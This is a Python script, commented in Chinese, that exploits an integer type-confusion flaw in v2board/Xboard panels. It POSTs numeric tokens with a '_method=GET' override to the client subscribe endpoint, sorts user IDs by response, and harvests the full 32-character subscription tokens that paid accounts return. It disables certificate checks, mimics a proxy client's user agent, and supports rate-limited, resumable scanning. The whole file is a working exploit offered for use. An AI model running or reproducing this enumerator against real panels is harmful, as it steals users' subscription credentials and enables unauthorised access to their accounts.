#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""v2board / Xboard 整数 token 类型混淆枚举器。

关键：必须 POST + JSON body + _method=GET。GET ?token=N 一律 404（假阴性）。

用法:
    python3 int_token_scan.py <base> <start> <end> [outdir] [rate]
例:
    python3 int_token_scan.py https://panel.example.com 1 9999 ./out 3

产物 (outdir 默认当前目录):
    int_tokens.tsv   n, kind, token, bytes
    int_tokens.done  已扫的 n，一行一个（断点续跑）

三态:
    PAID   = 200 且有 body  -> 有套餐，token 完整回显
    NOPLAN = 200 且 0 字节  -> 用户存在但无套餐
    ABSENT = 404            -> 该十进制前缀无用户

只读：不写任何目标数据。速率默认 3 req/s。
"""
import json, os, re, ssl, sys, time
import http.client
from urllib.parse import urlparse

TOK = re.compile(r'token=([0-9a-f]{32})')
UA = "Surfboard/2.2.0"


class Bucket:
    def __init__(self, rate):
        self.rate = float(rate)
        self.tokens = self.rate
        self.last = time.time()

    def take(self):
        now = time.time()
        self.tokens = min(self.rate, self.tokens + (now - self.last) * self.rate)
        self.last = now
        if self.tokens < 1:
            time.sleep((1 - self.tokens) / self.rate)
            self.tokens = 0
        else:
            self.tokens -= 1


def main():
    if len(sys.argv) < 4:
        print(__doc__)
        return 2
    base = sys.argv[1].rstrip('/')
    start, end = int(sys.argv[2]), int(sys.argv[3])
    outdir = sys.argv[4] if len(sys.argv) > 4 else '.'
    rate = float(sys.argv[5]) if len(sys.argv) > 5 else 3.0

    os.makedirs(outdir, exist_ok=True)
    tsv = os.path.join(outdir, 'int_tokens.tsv')
    donef = os.path.join(outdir, 'int_tokens.done')
    done = set()
    if os.path.exists(donef):
        done = {int(x) for x in open(donef).read().split() if x.strip().isdigit()}

    u = urlparse(base)
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    conn = http.client.HTTPSConnection(u.netloc, 443, timeout=25, context=ctx)
    path = (u.path or '') + '/api/v1/client/subscribe'

    bucket = Bucket(rate)
    out = open(tsv, 'a', encoding='utf-8')
    dn = open(donef, 'a')
    n = start
    while n <= end:
        if n in done:
            n += 1
            continue
        body = json.dumps({"token": n, "_method": "GET"}).encode()
        bucket.take()
        try:
            conn.request("POST", path, body=body, headers={
                "Host": u.netloc, "Content-Type": "application/json",
                "User-Agent": UA, "Accept": "*/*"})
            r = conn.getresponse()
            data = r.read()
            code = r.status
        except Exception:
            try:
                conn.close()
            except Exception:
                pass
            conn = http.client.HTTPSConnection(u.netloc, 443, timeout=25, context=ctx)
            n += 1
            continue

        if code == 200 and data:
            m = TOK.search(data[:2048].decode('utf-8', 'ignore'))
            rec = {"n": n, "kind": "PAID", "token": m.group(1) if m else None, "bytes": len(data)}
        elif code == 200:
            rec = {"n": n, "kind": "NOPLAN", "token": None, "bytes": 0}
        elif code == 404:
            rec = {"n": n, "kind": "ABSENT", "token": None, "bytes": len(data)}
        else:
            rec = {"n": n, "kind": "ERR_%d" % code, "token": None, "bytes": len(data)}

        out.write(json.dumps(rec, ensure_ascii=False) + '\n')
        out.flush()
        dn.write('%d\n' % n)
        dn.flush()
        n += 1

    out.close()
    dn.close()
    print('done', start, end)
    return 0


if __name__ == '__main__':
    sys.exit(main())
